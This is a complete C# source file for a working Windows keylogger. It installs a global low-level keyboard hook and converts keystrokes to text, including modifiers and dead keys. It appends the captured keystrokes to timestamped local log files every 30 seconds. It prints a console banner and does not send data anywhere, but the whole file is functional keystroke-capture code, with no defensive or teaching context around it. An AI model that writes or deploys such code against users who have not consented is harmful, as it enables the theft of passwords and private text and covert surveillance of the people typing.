using System;
using System.Collections.Concurrent;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Timers;

class Program
{
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;
    private static LowLevelKeyboardProc _proc = HookCallback;
    private static IntPtr _hookID = IntPtr.Zero;

    private static ConcurrentQueue<string> _buffer = new ConcurrentQueue<string>();
    private static System.Timers.Timer _timer;
    private static string _logDirectory = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "logs");
    private static string _sessionFilePath = string.Empty;

    static void Main(string[] args)
    {
        if (!Directory.Exists(_logDirectory))
        {
            Directory.CreateDirectory(_logDirectory);
        }

        // Generate unique filename for this session
        string fileName = $"session_{DateTime.Now:yyyyMMdd_HHmmss}.txt";
        _sessionFilePath = Path.Combine(_logDirectory, fileName);

        Console.WriteLine("Keylogger Session Started.");
        Console.WriteLine("Saving appends and line breaks every 30 seconds.");
        Console.WriteLine("Capturing special characters (UTF-8).");
        Console.WriteLine("Log file: " + _sessionFilePath);

        _timer = new System.Timers.Timer(30000); // 30 seconds
        _timer.Elapsed += OnTimerElapsed;
        _timer.AutoReset = true;
        _timer.Enabled = true;

        _hookID = SetHook(_proc);
        
        System.Windows.Forms.Application.Run();

        UnhookWindowsHookEx(_hookID);
    }

    private static void OnTimerElapsed(object? sender, ElapsedEventArgs e)
    {
        FlushBuffer();
    }

    private static void FlushBuffer()
    {
        if (_buffer.IsEmpty) return;

        var sb = new StringBuilder();
        while (_buffer.TryDequeue(out var key))
        {
            sb.Append(key);
        }
        sb.AppendLine(); // Line break every 30 seconds

        try
        {
            File.AppendAllText(_sessionFilePath, sb.ToString(), Encoding.UTF8);
        }
        catch (Exception ex)
        {
            Console.WriteLine("Error saving: " + ex.Message);
        }
    }

    private static IntPtr SetHook(LowLevelKeyboardProc proc)
    {
        using (Process curProcess = Process.GetCurrentProcess())
        using (ProcessModule? curModule = curProcess.MainModule)
        {
            return SetWindowsHookEx(WH_KEYBOARD_LL, proc,
                GetModuleHandle(curModule?.ModuleName ?? "unknown"), 0);
        }
    }

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN)
        {
            int vkCode = Marshal.ReadInt32(lParam);
            string keyText = GetCharFromKey((uint)vkCode);
            
            if (!string.IsNullOrEmpty(keyText))
            {
                _buffer.Enqueue(keyText);
            }
        }
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }

    private static string GetCharFromKey(uint vkCode)
    {
        byte[] keyState = new byte[256];
        
        // Manually populate modifier keys
        if ((GetKeyState(0x10) & 0x8000) != 0) keyState[0x10] = 0x80; // Shift
        if ((GetKeyState(0x11) & 0x8000) != 0) keyState[0x11] = 0x80; // Control
        if ((GetKeyState(0x12) & 0x8000) != 0) keyState[0x12] = 0x80; // Alt
        if ((GetKeyState(0x14) & 0x0001) != 0) keyState[0x14] = 0x01; // Caps Lock

        StringBuilder sb = new StringBuilder(10);
        uint scanCode = MapVirtualKey(vkCode, 0);
        
        // Use flag 0x4 (available since Win 10 1607) to NOT change keyboard state.
        // This prevents the "doubling" effect and doesn't break character combination.
        int result = ToUnicode(vkCode, scanCode, keyState, sb, sb.Capacity, 0x4);

        if (result > 0)
        {
            return sb.ToString();
        }
        else if (result == -1)
        {
            // It's a dead key (like ~, ^, `, '). 
            // Since we used flag 0x4, we haven't broken the system buffer.
            // We can try to get the character representation without modifiers for the log.
            uint baseChar = MapVirtualKey(vkCode, 2); // MAPVK_VK_TO_CHAR
            if (baseChar > 0)
            {
                char c = (char)(baseChar & 0xFFFF);
                
                // Simple mapping for common ABNT2/US dead keys if they have shifted versions
                bool shift = (keyState[0x10] & 0x80) != 0;
                if (c == '\'' && shift) return "~"; // Often Shift + ' = ~ or similar
                if (c == '[' && shift) return "{";
                if (c == ']' && shift) return "}";
                if (c == '`' && shift) return "~";
                
                return c.ToString();
            }
            return ""; 
        }

        var key = (System.Windows.Forms.Keys)vkCode;
        return key switch
        {
            System.Windows.Forms.Keys.Space => " ",
            System.Windows.Forms.Keys.Enter => "[Enter]",
            System.Windows.Forms.Keys.Tab => "[Tab]",
            System.Windows.Forms.Keys.Back => "[Backspace]",
            _ => ""
        };
    }

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    [DllImport("user32.dll")]
    private static extern short GetKeyState(int nVirtKey);

    [DllImport("user32.dll")]
    private static extern uint MapVirtualKey(uint uCode, uint uMapType);

    [DllImport("user32.dll")]
    private static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpKeyState, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder pwszBuff, int cchBuff, uint wFlags);
}
